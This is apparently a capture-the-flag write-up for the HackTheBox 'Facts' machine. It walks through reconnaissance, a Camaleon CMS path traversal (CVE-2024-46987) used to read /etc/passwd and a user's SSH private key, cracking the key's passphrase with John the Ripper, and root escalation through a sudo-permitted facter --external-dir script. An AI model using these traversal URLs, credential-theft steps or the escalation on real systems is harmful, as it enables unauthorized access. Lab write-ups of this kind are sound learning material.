# Facts - HackTheBox

|            |         |
| ---------- | ------- |
| Difficulty | Easy    |
| OS         | Linux   |
| Status     | Retired |

## Summary

```
Attack path: Camaleon CMS path traversal (CVE-2024-46987) → arbitrary file read → trivia's SSH private key → passphrase crack → SSH foothold → `sudo facter --external-dir` misconfiguration → root
```


## 1. Reconnaissance

### 1.1 Nmap scan

`nmap -sC -sV -T5 -p- <TARGET-IP>`

Output:
```
22/tcp    open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http    nginx 1.26.3 (Ubuntu)
|_http-server-header: nginx/1.26.3 (Ubuntu)
|_http-title: Did not follow redirect to http://facts.htb/
54321/tcp open  http    Golang net/http server
|_http-title: Did not follow redirect to http://<TARGET-IP>:9001
```
**Notes**
- SSH and two HTTP services identified (80, 54321)
- Redirection to facts.htb
- Possible Golang-based HTTP service on port 54321 and nginx 1.26.3 on port 80

---

## 2. Enumeration

### 2.1 Web Enumeration

**Notes**
- No interesting findings were identified in the web interface

### 2.2 Fuzzing

`ffuf -u http://facts.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -fw 1328`

Output:
```
admin                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2256ms]
admin.cgi               [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2230ms]
admin.php               [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2185ms]
admin.pl                [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2175ms]
```

**Notes**
-  Multiple admin-related endpoints identified (/admin, /admin.php)

### 2.3 Admin endpoint

`http://facts.htb/admin/login`

**Notes**
- Verify default credentials
- The application allows you to create a new account

### 2.4 Create the new account and authenticate

**Notes**
- Camaleon CMS Version 2.9.0

## 3. Exploitation

### 3.1 Looking for exploitation methods

The exploit was adapted from a publicly available PoC demonstrating this vulnerability:
[CVE-2024-46987](https://strobes.co/vi/cve/CVE-2024-46987/)

**Notes**
CVE-2024-46987 is a path traversal vulnerability. It allows access to files outside of the intended directory by manipulating file paths.
This vulnerability occurs due to improper validation of user input.

### 3.2 Exploitation

`http://facts.htb/admin/media/download_private_file?file=../../../../../../../../etc/passwd`

Output:

```
trivia:x:1000:1000:facts.htb:/home/trivia:/bin/bash
william:x:1001:1001::/home/william:/bin/bash
```
**Notes**
- The output reveals the contents of the /etc/passwd file
- Two users with valid shells were identified: Trivia and William
- This suggests potential access to user directories and sensitive files

### 3.3 User flag

`http://facts.htb/admin/media/download_private_file?file=../../../../../../../../home/william/user.txt`

Output:
`User Flag`

**Notes**
- The path traversal vulnerability allows retrieval of the user flag
- Now we need to find the way to get initial access for root flag

## 4. Initial Access

### 4.1 Looking for SSH keys

`http://facts.htb/admin/media/download_private_file?file=../../../../../../../../home/trivia/.ssh/id_ed25519`

Output:
`SSH PRIVATE KEY`

**Notes**
- The .ssh directory is known to store SSH private keys
- Standard private key names were tested, leading to retrieval of the SSH private key for user Trivia

### 4.2 Authentication with SSH key

`chmod 600 id_ed25519`

```
ssh -i id_ed25519 trivia@facts.htb
Enter passphrase for key 'id_ed25519':
```

**Notes**
- Proper permissions were set, as SSH requires private keys to be accessible only by the owner
- SSH authentication was attempted, but passphrase is required to proceed

### 4.3 Cracking SSH Passphrase

`ssh2john id_ed25519 > ssh.hash`

`john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash`

Output:

`CRACKED PASSPHRASE`

**Notes**
- The SSH private key was converted into a hash format using ssh2john
- The hash was cracked using John the Ripper with a common wordlist
- The passphrase was successfully recovered in plaintext

### 4.4 SSH authentication

`ssh -i id_ed25519 trivia@facts.htb`

```
trivia@facts:~$ whoami
trivia
```

**Notes**
- Initial access to the system was successfully obtained using the recovered SSH key
- This confirms valid credentials for user Trivia

## 5. Local Privilege Escalation

### 5.1 Checking user privilege

`sudo -l`

Output:

```
Matching Defaults entries for trivia on facts:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User trivia may run the following commands on facts:
    (ALL) NOPASSWD: /usr/bin/facter
```

**Notes**
- User Trivia can execute /usr/bin/facter with sudo privileges without a password
- This may allow privilege escalation if the binary can be abused

### 5.2 Analyzing the facter binary

`sudo /usr/bin/facter --help`

Output:

```
Usage
=====

  facter [options] [query] [query] [...]

Options
=======
           [--color]                      Enable color output.
           [--no-color]                   Disable color output.
        -c [--config]                     The location of the config file.
           [--custom-dir]                 A directory to use for custom facts.
        -d [--debug]                      Enable debug output.
           [--external-dir]               A directory to use for external facts.
           [--hocon]                      Output in Hocon format.
        -j [--json]                       Output in JSON format.
        -l [--log-level]                  Set logging level. Supported levels are: none, trace, debug, info, warn, error, and fatal.
           [--no-block]                   Disable fact blocking.
           [--no-cache]                   Disable loading and refreshing facts from the cache
           [--no-custom-facts]            Disable custom facts.
           [--no-external-facts]          Disable external facts.
           [--no-ruby]                    Disable loading Ruby, facts requiring Ruby, and custom facts.
           [--trace]                      Enable backtraces for custom facts.
           [--verbose]                    Enable verbose (info) output.
           [--show-legacy]                Show legacy facts when querying all facts.
        -y [--yaml]                       Output in YAML format.
           [--strict]                     Enable more aggressive error reporting.
        -t [--timing]                     Show how much time it took to resolve each fact
           [--sequential]                 Resolve facts sequentially
           [--http-debug]                 Whether to write HTTP request and responses to stderr. This should never be used in production.
        -p [--puppet]                     Load the Puppet libraries, thus allowing Facter to load Puppet-specific facts.
        -v [--version]                    Print the version
           [--list-block-groups]          List block groups
           [--list-cache-groups]          List cache groups
        -h [--help]                       Help for all arguments
```

**Notes**
- Facter is a tool used to collect and display system information ('facts')
- The --external-dir option allows loading facts from a user-controlled directory
- This behavior may allow privilege escalation

### 5.3 Privilege escalation via Facter

Script:
```
#!/bin/bash 
flag=$(cat /root/root.txt)
echo "rootflag=$flag"
```

Exec:
`chmod +x /tmp/<script>.sh`
` sudo /usr/bin/facter --external-dir /tmp/ | grep root`

Output:
`ROOT FLAG`

**Notes**
- Facter executed the script with root privileges via the --external-dir option
- This resulted in disclosure of the root flag

**Script explanation**
- This script reads the /root/root.txt file and assigns its content to a variable. It then outputs the value in a key=value format, which is parsed by Facter as a custom fact. This behavior leads to disclosure of the root flag.
